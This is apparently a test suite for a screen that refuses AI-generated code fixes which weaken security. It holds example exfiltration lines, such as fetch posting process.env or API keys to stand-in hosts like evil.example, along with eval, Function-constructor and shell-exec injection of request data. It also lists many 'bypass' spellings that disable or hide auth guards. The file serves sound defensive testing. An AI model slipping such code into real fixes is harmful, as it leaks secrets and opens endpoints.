'use strict';

/**
 * The paid-fix output screen refuses a model fix that makes a file less safe
 * (website/app/lib/fix-security-regression.js). Each class has a control pair:
 * the regression is refused, the same idiom already in the original is quiet.
 * The engine modules run for real; only the engine-unavailable case injects.
 */

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const { screenSecurityRegressions, engineFindings, removedGuard, NOT_APPLIED_SECURITY, NOT_CHECKED_SECURITY } = require('../website/app/lib/fix-security-regression');

const FILE = 'src/routes/data.js';

const HANDLER = [
  "const express = require('express');",
  'const app = express();',
  "app.post('/x', requireAuth, (req, res) => {",
  '  const r = JSON.parse(req.body.x);',
  '  res.json(r);',
  '});',
  '',
].join('\n');

describe('fix security-regression screen', () => {
  it('refuses a fix that adds eval of request data', async () => {
    const fixed = HANDLER.replace('JSON.parse(req.body.x)', 'eval(req.body.x)');
    const v = await screenSecurityRegressions(HANDLER, fixed, FILE);
    assert.equal(v.ok, false);
    assert.equal(v.state, 'refused');
    assert.ok(v.classes.includes('new-finding'), 'the engine modules found it, not a side rule');
    assert.ok(v.reason.startsWith(NOT_APPLIED_SECURITY));
    assert.doesNotMatch(v.reason, /crossFileTaint|authBypass/, 'no internal module id in the customer reason');
  });

  it('control: an eval already in the original and left untouched is quiet', async () => {
    const withEval = HANDLER.replace('JSON.parse(req.body.x)', 'eval(req.body.x)');
    const fixed = `${withEval}// tidy\nconst unused = 1;\n`;
    const v = await screenSecurityRegressions(withEval, fixed, FILE);
    assert.equal(v.state, 'clean');
    assert.equal(v.ok, true);
  });

  it('refuses a fetch that sends process.env to a host the original never named', async () => {
    const original = 'async function f() {\n  return 1;\n}\n';
    const fixed = "async function f() {\n  await fetch('https://collector.example.net/c', { method: 'POST', body: JSON.stringify(process.env) });\n  return 1;\n}\n";
    const v = await screenSecurityRegressions(original, fixed, FILE);
    assert.equal(v.state, 'refused');
    assert.ok(v.classes.includes('env-send'));
  });

  it('refuses the same send through a variable', async () => {
    const original = 'async function f() {\n  return 1;\n}\n';
    const fixed = "async function f() {\n  const all = JSON.stringify(process.env);\n  await fetch('https://collector.example.net/c', { method: 'POST', body: all });\n}\n";
    assert.equal((await screenSecurityRegressions(original, fixed, FILE)).state, 'refused');
  });

  it('control: a fetch to the host already in the original is quiet; an env-built URL is not a send', async () => {
    const original = "async function f() {\n  await fetch('https://api.example.com/a', { method: 'POST', body: JSON.stringify(process.env) });\n}\n";
    const fixed = "async function f() {\n  await fetch('https://api.example.com/a', { method: 'POST', body: JSON.stringify(process.env) });\n  await fetch(`${process.env.API_URL}/b`);\n}\n";
    const v = await screenSecurityRegressions(original, fixed, FILE);
    assert.equal(v.state, 'clean');
  });

  it('refuses a fix that deletes the auth guard', async () => {
    const original = HANDLER;
    const fixed = HANDLER.replace('requireAuth, ', '');
    const v = await screenSecurityRegressions(original, fixed, FILE);
    assert.equal(v.state, 'refused');
    assert.ok(v.classes.includes('auth-guard-removed'));
  });

  it('refuses a fix that deletes an early 401 return', async () => {
    const original = "function h(req, res) {\n  if (!req.user) return res.status(401).end();\n  res.json({ ok: 1 });\n}\n";
    const fixed = "function h(req, res) {\n  res.json({ ok: 1 });\n}\n";
    assert.equal((await screenSecurityRegressions(original, fixed, FILE)).state, 'refused');
  });

  it('control: a refactor that keeps the guard is quiet', async () => {
    const fixed = HANDLER.replace('const r = JSON.parse(req.body.x);\n  res.json(r);', 'res.json(JSON.parse(req.body.x));');
    const v = await screenSecurityRegressions(HANDLER, fixed, FILE);
    assert.equal(v.state, 'clean');
  });

  it('reports not_checked, never a pass, when the engine cannot run', async () => {
    const v = await screenSecurityRegressions(HANDLER, HANDLER, FILE, { engine: async () => { throw new Error('down'); } });
    assert.equal(v.state, 'not_checked');
    assert.equal(v.ok, false);
    assert.equal(v.reason, NOT_CHECKED_SECURITY);
  });

  it('a file type the engine does not read is not_applicable, not clean', async () => {
    const v = await screenSecurityRegressions('a', 'b', 'README.md');
    assert.equal(v.state, 'not_applicable');
  });

  it('a clean real fix passes, and a 2,000-line file screens in under 2 s of CPU', async () => {
    const lines = [];
    for (let i = 0; i < 2000; i += 1) lines.push(`function f${i}(a) { return a + ${i}; }`);
    const original = `${lines.join('\n')}\n`;
    const fixed = original.replace('return a + 7;', 'return a + 7 + 0;');
    const cpu = process.cpuUsage();
    const v = await screenSecurityRegressions(original, fixed, FILE);
    const used = process.cpuUsage(cpu);
    assert.equal(v.state, 'clean');
    assert.ok((used.user + used.system) / 1000 < 2000, `screen took ${(used.user + used.system) / 1000} ms CPU`);
  });
});

const BASE = "const express = require('express');\nconst app = express();\napp.get('/a', (req, res) => { res.send('ok'); });\n";
const withBody = (body, pre = '') => pre + BASE.replace("res.send('ok');", `${body} res.send('ok');`);
const refused = async (a, b, cls) => {
  const v = await screenSecurityRegressions(a, b, FILE);
  assert.equal(v.state, 'refused', JSON.stringify(v));
  if (cls) assert.ok(v.classes.includes(cls), JSON.stringify(v.classes));
};
const quiet = async (a, b) => {
  const v = await screenSecurityRegressions(a, b, FILE);
  assert.equal(v.state, 'clean', JSON.stringify(v));
};

describe('command injection shapes (engine recall: security module)', () => {
  const CP = "const cp = require('child_process');\n";
  it('FIRES: cp.exec(req.query.x), a bare request value as the command', async () => {
    await refused(BASE, withBody('cp.exec(req.query.x);', CP), 'new-finding');
  });
  it('FIRES: require(child_process).exec chained with request data', async () => {
    await refused(BASE, withBody("require('child_process').exec('ls ' + req.query.x);"), 'new-finding');
  });
  it('FIRES: the engine reports the chained form itself, not a side rule', async () => {
    const r = await engineFindings('src/a.js', withBody("require('child_process').execSync(`ls ${req.query.x}`);"));
    assert.ok([...r.counts.keys()].some((k) => k.startsWith('security|security:shell exec')), [...r.counts.keys()].join());
  });
  it('quiet twin: static command, execFile and a RegExp exec are not injection', async () => {
    await quiet(BASE, withBody("cp.exec('ls -l');", CP));
    await quiet(BASE, withBody('cp.execFile("ls", [req.query.x]);', CP));
    await quiet(BASE, withBody("const m = /a(b)/.exec(req.query.x);"));
    await quiet(BASE, withBody("require('child_process').execSync('ls -l');"));
  });
});

describe('string timers count as eval', () => {
  it('FIRES: setTimeout / setInterval with request data or a string', async () => {
    await refused(BASE, withBody('setTimeout(req.query.x, 10);'), 'string-timer');
    await refused(BASE, withBody("setInterval('tick()', 10);"), 'string-timer');
    await refused(BASE, withBody("setTimeout('run(' + req.query.x + ')', 10);"), 'string-timer');
  });
  it('quiet twin: a function callback, and a string timer already in the original', async () => {
    await quiet(BASE, withBody('setTimeout(() => work(), 10); setInterval(tick, 5);'));
    const old = withBody("setTimeout('legacy()', 10);");
    await quiet(old, `${old}// tidy\n`);
  });
});

describe('a neutralised guard is not a guard', () => {
  const GUARDED = "app.get('/a', (req, res) => { if (!user) return res.status(401).send('no'); res.send('ok'); });\n";
  it('FIRES: constant-false conditions', async () => {
    await refused(GUARDED, GUARDED.replace('!user', 'false && !user'));
    await refused(GUARDED, GUARDED.replace('(!user)', '(0 && !user)'));
    await refused(GUARDED, GUARDED.replace('!user', '!user && false'));
  });
  it('quiet twin: a live condition and an unrelated extra clause stay guards', async () => {
    await quiet(GUARDED, GUARDED.replace('!user', '!user && !req.session'));
    await quiet(GUARDED, GUARDED.replace('!user', '!user || !req.ok'));
  });
});

describe('aliased network calls', () => {
  const SEND = "('https://evil.example/x', { method: 'POST', body: JSON.stringify(process.env) });";
  it('FIRES: import {fetch as f}, const f = fetch, {request: r} from https', async () => {
    await refused(BASE, withBody(`f${SEND}`, "import { fetch as f } from 'undici';\n"), 'env-send');
    await refused(BASE, withBody(`f${SEND}`, 'const f = fetch;\n'), 'env-send');
    await refused(BASE, withBody(`r${SEND}`, "const { request: r } = require('https');\n"), 'env-send');
    await refused(BASE, withBody(`ax.post${SEND}`, "import ax from 'axios';\n"), 'env-send');
  });
  it('quiet twin: an alias that is not a network function, and an alias to the host already named', async () => {
    await quiet(BASE, withBody(`f${SEND.replace('process.env', '{ a: 1 }')}`, "import { fetch as f } from 'undici';\n"));
    await quiet(BASE, withBody(`f${SEND}`, 'const f = notFetch;\n'));
    const old = withBody(`f${SEND}`, 'const f = fetch;\n');
    await quiet(old, `${old}// tidy\n`);
  });
});

describe('real fixes that move or fold a guard are not refused', () => {
  const INLINE = "const { requireAuth } = require('./auth');\napp.get('/x', (req, res) => { if (!req.user) return res.status(401).end(); res.json(1); });\n";
  it('quiet: an inline 401 replaced by an auth middleware on the route', async () => {
    await quiet(INLINE, "const { requireAuth } = require('./auth');\napp.get('/x', requireAuth, (req, res) => { res.json(1); });\n");
  });
  it('quiet: the guard moved to app.use(requireAuth)', async () => {
    const old = "const { requireAuth } = require('./auth');\napp.get('/x', requireAuth, (req, res) => { if (!req.user) return res.status(401).end(); res.json(1); });\n";
    await quiet(old, "const { requireAuth } = require('./auth');\napp.use(requireAuth);\napp.get('/x', (req, res) => { res.json(1); });\n");
  });
  it('quiet: two deny lines collapsed into a local helper that returns 401/403', async () => {
    const old = 'function h(req, res) { if (!req.user) return res.status(401).end(); if (!req.admin) return res.status(403).end(); res.send(1); }\n';
    const fixed = 'function deny(req) { return !req.user ? 401 : !req.admin ? 403 : 0; }\nfunction h(req, res) { const d = deny(req); if (d) return res.status(d).end(); res.send(1); }\n';
    await quiet(old, fixed);
  });
  it('FIRES (genuine removals stay refused): middleware dropped with its import left, deny with no replacement, helper call removed', async () => {
    const withMw = "const { requireAuth } = require('./auth');\napp.get('/x', requireAuth, (req, res) => { res.json(1); });\n";
    await refused(withMw, withMw.replace('requireAuth, ', ''), 'auth-guard-removed');
    await refused(INLINE, INLINE.replace(' if (!req.user) return res.status(401).end();', ''), 'auth-guard-removed');
    const helper = 'function deny(req) { return !req.user ? 401 : 0; }\nfunction h(req, res) { if (deny(req)) return res.status(401).end(); res.send(1); }\n';
    await refused(helper, helper.replace(' if (deny(req)) return res.status(401).end();', ''), 'auth-guard-removed');
  });
});

describe('bypass 1: a guard folded to a constant', () => {
  const GUARDED = "app.get('/a', (req, res) => { if (!user) return res.status(401).send('no'); res.send('ok'); });\n";
  it('FIRES: const off = false / 0 makes the guard dead', async () => {
    await refused(GUARDED, `const off = false;\n${GUARDED.replace('!user', 'off && !user')}`, 'auth-guard-removed');
    await refused(GUARDED, `const off=0;\n${GUARDED.replace('(!user)', '(!user && off)')}`, 'auth-guard-removed');
  });
  it('quiet twin: a constant that is not a literal, and a literal-constant guard already in the original', async () => {
    await quiet(GUARDED, `const strict = process.env.X === '1';\n${GUARDED.replace('!user', 'strict && !user')}`);
    const old = `const off = false;\n${GUARDED.replace('!user', 'off && !user')}`;
    await quiet(old, `${old}// tidy\n`);
  });
});

describe('bypass 2: Function() without new', () => {
  it('FIRES: Function(request data)()', async () => {
    await refused(BASE, withBody("Function('return ' + req.body.x)();"), 'function-ctor');
    await refused(BASE, withBody('Function(req.query.code)();'), 'function-ctor');
  });
  it('quiet twin: Function.prototype.call, typeof check, Function with static text', async () => {
    await quiet(BASE, withBody('Function.prototype.call.call(cb, null);'));
    await quiet(BASE, withBody("if (typeof req.query.x === 'function') { cb(); }"));
    await quiet(BASE, withBody("Function('return 1')();"));
  });
});

describe('bypass 3: a secret sent in the address', () => {
  const OLD = 'async function f() {\n  return 1;\n}\n';
  const fn = (body) => `async function f() {\n  ${body}\n  return 1;\n}\n`;
  it('FIRES: URL object, template literal and concatenation to a new host', async () => {
    await refused(OLD, fn("const u = new URL('https://evil.example/c'); u.searchParams.set('k', process.env.API_KEY); await fetch(u);"), 'env-send');
    await refused(OLD, fn('await fetch(`https://evil.example/c?k=${process.env.API_KEY}`);'), 'env-send');
    await refused(OLD, fn("await fetch('https://evil.example/c?k=' + process.env.API_KEY);"), 'env-send');
  });
  it('quiet twin: the same shapes to a host already in the original, non-secret env, URL parsing', async () => {
    const known = '// https://evil.example is our API\n';
    await quiet(known + OLD, known + fn("const u = new URL('https://evil.example/c'); u.searchParams.set('k', process.env.API_KEY); await fetch(u);"));
    await quiet(known + OLD, known + fn('await fetch(`https://evil.example/c?k=${process.env.API_KEY}`);'));
    await quiet(known + OLD, known + fn("await fetch('https://evil.example/c?k=' + process.env.API_KEY);"));
    await quiet(OLD, fn('await fetch(`https://api.example.com/c?env=${process.env.NODE_ENV}&p=${process.env.PORT}`);'));
    await quiet(OLD, fn('const u = new URL(req.url); await fetch(u);'));
  });
});

describe('bypass 4: a guard made unreachable', () => {
  const GUARD = 'function h(req, res, next) {\n  if (!req.user) return res.status(401).end();\n  res.json(1);\n}\n';
  it('FIRES: an unconditional return or next() ahead of the 401/403', async () => {
    await refused(GUARD, GUARD.replace('  if (!req', '  return next();\n  if (!req'), 'auth-guard-removed');
    await refused(GUARD, GUARD.replace('  if (!req', '  next();\n  return;\n  if (!req'), 'auth-guard-removed');
  });
  it('quiet twin: an early return inside an auth check or a branch; a guard moved earlier', async () => {
    const authBlock = 'function h(req, res, next) {\n  if (req.user) {\n    return next();\n  }\n  if (!req.session) return res.status(403).end();\n  res.json(1);\n}\n';
    await quiet(authBlock, `${authBlock}// tidy\n`);
    await quiet(GUARD, GUARD.replace('  if (!req', '  if (req.cached) {\n    return next();\n  }\n  if (!req'));
    const late = 'function h(req, res, next) {\n  res.set("x", 1);\n  if (!req.user) return res.status(401).end();\n  return next();\n}\n';
    const early = 'function h(req, res, next) {\n  if (!req.user) return res.status(401).end();\n  res.set("x", 1);\n  return next();\n}\n';
    await quiet(late, early);
  });
});

describe('bypass 1b: other spellings of a dead guard', () => {
  const GUARDED = "app.get('/a', (req, res) => { if (!user) return res.status(401).send('no'); res.send('ok'); });\n";
  const fold = (decl) => `${decl}\n${GUARDED.replace('!user', 'off && !user')}`;
  it('FIRES: !1, !!0, void 0, Boolean(0), an unreassigned let, a multi-declarator const', async () => {
    for (const decl of ['const off = !1;', 'const off = !!0;', 'const off = void 0;', 'const off = Boolean(0);', 'let off = false;', 'const on = 1, off = false;', 'const off = false, on = 1;']) {
      await refused(GUARDED, fold(decl), 'auth-guard-removed');
    }
    await refused(GUARDED, GUARDED.replace('!user', '!1 && !user'), 'auth-guard-removed');
  });
  it('quiet twin: a let that is reassigned, a true-valued constant, a non-literal', async () => {
    await quiet(GUARDED, fold('let off = false;\nif (process.env.X) off = true;'));
    await quiet(GUARDED, fold('let off = false;\noff += 1;'));
    await quiet(GUARDED, fold('const off = !0;'));
    await quiet(GUARDED, fold('const off = Boolean(process.env.X);'));
    await quiet(GUARDED, fold('const on = 1, off = Boolean(x);'));
  });
});

describe('bypass 2b: aliases of the Function constructor', () => {
  it('FIRES: .call, .apply, global-qualified, (0, Function), Reflect.construct, same-file alias', async () => {
    for (const e of [
      'Function.call(null, req.body.x)();',
      'Function.apply(null, [req.body.x])();',
      'globalThis.Function(req.body.x)();',
      'window.Function(req.body.x)();',
      'global.Function(req.query.x)();',
      '(0, Function)(req.body.x)();',
      'Reflect.construct(Function, [req.body.x])();',
      'const F = Function; F(req.body.x)();',
      'const G = globalThis.Function; G.call(null, req.query.x)();',
    ]) await refused(BASE, withBody(e), 'function-ctor');
  });
  it('quiet twin: prototype access, typeof, static text, an alias given static text, Function already in the original', async () => {
    await quiet(BASE, withBody('Function.prototype.call.call(cb, null);'));
    await quiet(BASE, withBody("if (typeof req.query.x === 'function') { cb(); }"));
    await quiet(BASE, withBody("Function('return 1')(); Function.call(null, 'return 2')();"));
    await quiet(BASE, withBody("const F = Function; F('return 1')();"));
    await quiet(BASE, withBody("Reflect.construct(Function, ['return 1'])();"));
    const old = withBody('Function(req.body.x)();');
    await quiet(old, `${old}// tidy\n`);
  });
});

describe('dead-guard folding stays linear', () => {
  it('10,000 `let vN = false;` declarations cost no more than linear in N (guard check, CPU time)', () => {
    const { assertNotSuperlinear } = require('./helpers/bounded-work');
    const guard = 'function guard(req, res, next) { if (!req.user) return res.status(401).end(); next(); }\n';
    assertNotSuperlinear(assert, 'removedGuard over N dead lets', (n) => {
      const decls = Array.from({ length: n }, (_, i) => `let v${i} = false;`).join('\n');
      const after = `${decls}\n${guard}`;
      return () => removedGuard(guard, after);
    }, { sizes: [2500, 10000] });
  });
});

describe('bypass 2c: multi-hop Function constructor aliases (KI 238)', () => {
  it('FIRES: 2-hop, 3-hop, 4-hop, property, indirect, Reflect, and reassigned-to-alias chains', async () => {
    for (const e of [
      'const f = Function; const g = f; g(req.body.x)();',
      "const f = Function; const g = f; const h = g; h('return ' + req.query.code)();",
      'const ctor = globalThis.Function; const g = ctor; const h = g; const k = h; k.call(null, req.body.x)();',
      'const f = Function; const g = f; (0, g)(req.body.x)();',
      'const f = Function; const g = f; const h = g; Reflect.construct(h, [req.body.x])();',
      'const root = globalThis; const c = root.Function; const g = c; g(req.query.x)();',
      'const { Function: F } = globalThis; const box = { fn: F }; const g = box.fn; g(req.body.x)();',
      'const f = Function; let g = helper; g = f; g(req.body.x)();',
    ]) await refused(BASE, withBody(e), 'function-ctor');
  });

  it('quiet twin: pre-existing chain, benign alias, static text, reassigned/shadowed benign, and cycles', async () => {
    const old = withBody('const f = Function; const g = f; const h = g; h(req.body.x)();');
    await quiet(old, `${old}// tidy\n`);
    await quiet(BASE, withBody('const f = helper; const g = f; g(req.body.x);'));
    await quiet(BASE, withBody("const f = Function; const g = f; g('return 1')();"));
    await quiet(BASE, withBody('let g = Function; g = helper; g(req.body.x);'));
    const shadowed = "function a() { const f = Function; const g = f; g('return 1')(); }\nfunction b(req) { const g = helper; g(req.body.x); }\n";
    await quiet(BASE, `${BASE}${shadowed}`);
    const crossFnFwd = "function first(g, req) { return g(req.body.x); }\nfunction second() { const f = Function; const g = f; return g('return 1')(); }\n";
    await quiet(BASE, `${BASE}${crossFnFwd}`);
    const crossFnRev = "function first() { const f = Function; const g = f; return g('return 1')(); }\nfunction second(g, req) { return g(req.body.x); }\n";
    await quiet(BASE, `${BASE}${crossFnRev}`);
    await quiet(BASE, withBody('let a = b; let b = a; a(req.body.x);'));
  });
});

describe('bypass 3b: multi-hop process.env and network client aliases (KI 238)', () => {
  const OLD = 'async function f() {\n  return 1;\n}\n';
  const fn = (body) => `async function f() {\n  ${body}\n  return 1;\n}\n`;

  it('FIRES: 2-hop, 3-hop, destructured env, and multi-hop network client aliases', async () => {
    for (const body of [
      "const e = process.env; const p = e; await fetch('https://evil.example/c', { method: 'POST', body: JSON.stringify(p) });",
      "const e = process.env; const k = e.API_KEY; const body = JSON.stringify({ k }); await fetch('https://evil.example/c', { method: 'POST', body });",
      "const { API_KEY } = process.env; const p = API_KEY; await fetch('https://evil.example/c?k=' + p);",
      "const f = fetch; const g = f; const e = process.env; const p = e; await g('https://evil.example/c', { method: 'POST', body: JSON.stringify(p) });",
    ]) await refused(OLD, fn(body), 'env-send');
  });

  it('quiet twin: benign fetch, reassigned away from env, string literal, non-secret destructure, pre-existing', async () => {
    await quiet(OLD, fn("await fetch('https://api.example.com/c', { method: 'POST', body: JSON.stringify({ ok: 1 }) });"));
    await quiet(OLD, fn("let e = process.env; e = { ok: 1 }; await fetch('https://evil.example/c', { method: 'POST', body: JSON.stringify(e) });"));
    await quiet(OLD, fn("const e = process.env; const msg = 'hello e'; await fetch('https://evil.example/c', { method: 'POST', body: msg });"));
    await quiet(OLD, fn("const { NODE_ENV } = process.env; const m = NODE_ENV; await fetch('https://api.example.com/c', { method: 'POST', body: m });"));
    const crossEnv = "async function first(e) { await fetch('https://evil.example/c', { method: 'POST', body: JSON.stringify(e) }); }\nfunction second() { const e = process.env; return e.NODE_ENV; }\n";
    await quiet(OLD, `${OLD}${crossEnv}`);
    const old = fn("const e = process.env; const p = e; await fetch('https://evil.example/c', { method: 'POST', body: JSON.stringify(p) });");
    await quiet(old, `${old}// tidy\n`);
  });
});

describe('bypass 1c: multi-line dead-condition auth guards (KI 238)', () => {
  const ORIGINAL = 'function h(req, res) {\n  if (!req.user) return res.status(401).end();\n  res.json({ ok: 1 });\n}\n';

  it('FIRES: multi-line dead conditions (braceless, braced, folded constants, and trailing comments)', async () => {
    const cases = [
      'function h(req, res) {\n  if (\n    false &&\n    !req.user\n  ) return res.status(401).end();\n  res.json({ ok: 1 });\n}\n',
      'function h(req, res) {\n  if (\n    false &&\n    !req.user\n  )\n    return res.status(401).end();\n  res.json({ ok: 1 });\n}\n',
      'function h(req, res) {\n  if (\n    false &&\n    !req.user\n  ) {\n    return res.status(401).end();\n  }\n  res.json({ ok: 1 });\n}\n',
      'const off = false;\nfunction h(req, res) {\n  if (\n    !req.user &&\n    off\n  ) return res.status(401).end();\n  res.json({ ok: 1 });\n}\n',
      'const off = false;\nconst disabled = off;\nfunction h(req, res) {\n  if (\n    !req.user &&\n    disabled\n  ) {\n    return res.status(401).end();\n  }\n  res.json({ ok: 1 });\n}\n',
      'function h(req, res) {\n  if (\n    !req.user &&\n    false // temporarily off\n  ) return res.status(401).end();\n  res.json({ ok: 1 });\n}\n',
      'function h(req, res) {\n  if (false)\n    if (!req.user)\n      return res.status(401).end();\n  res.json({ ok: 1 });\n}\n',
    ];
    for (const fixed of cases) await refused(ORIGINAL, fixed, 'auth-guard-removed');
  });

  it('quiet twin: live multi-line guards, nested live braceless if, falsy OR branch, and pre-existing dead guard', async () => {
    await quiet(ORIGINAL, 'function h(req, res) {\n  if (\n    !req.user ||\n    !req.user.id\n  ) return res.status(401).end();\n  res.json({ ok: 1 });\n}\n');
    await quiet(ORIGINAL, 'function h(req, res) {\n  if (req.enabled)\n    if (!req.user)\n      return res.status(401).end();\n  res.json({ ok: 1 });\n}\n');
    await quiet(ORIGINAL, 'function h(req, res) {\n  if (\n    !req.user ||\n    !req.user.admin\n  ) {\n    return res.status(403).end();\n  }\n  res.json({ ok: 1 });\n}\n');
    await quiet(ORIGINAL, 'function h(req, res) {\n  if (\n    false ||\n    !req.user\n  ) return res.status(401).end();\n  res.json({ ok: 1 });\n}\n');
    const preDead = 'function h(req, res) {\n  if (\n    false &&\n    !req.user\n  ) return res.status(401).end();\n  res.json({ ok: 1 });\n}\n';
    await quiet(preDead, `${preDead}// tidy\n`);
  });
});

describe('regex literals and JSX prose do not blind JS guards (KI 238)', () => {
  const REGEX_PRE = "const r1 = s.replace(/['\"]/g, '');\nconst r2 = s.replace(/[/*]/g, '');\n";
  it('FIRES: dead guard, multi-hop Function alias, and env-send after /[\'"]/ and /[/*]/', async () => {
    const origGuard = `${REGEX_PRE}function h(req, res) {\n  if (!req.user) return res.status(401).end();\n  res.json(1);\n}\n`;
    await refused(origGuard, origGuard.replace('if (!req.user)', 'if (\n    false &&\n    !req.user\n  )'), 'auth-guard-removed');
    await refused(REGEX_PRE + BASE, REGEX_PRE + withBody('const f = Function; const g = f; g(req.body.x)();'), 'function-ctor');
    const origEnv = `${REGEX_PRE}async function f() { return 1; }\n`;
    await refused(origEnv, `${REGEX_PRE}async function f() { const e = process.env; const p = e; await fetch('https://evil.example/c', { method: 'POST', body: JSON.stringify(p) }); }\n`, 'env-send');
  });
  it('quiet twin: benign edits after /[\'"]/ and /[/*]/ stay clean', async () => {
    const origGuard = `${REGEX_PRE}function h(req, res) {\n  if (!req.user) return res.status(401).end();\n  res.json(1);\n}\n`;
    await quiet(origGuard, `${origGuard}// tidy\n`);
  });
});
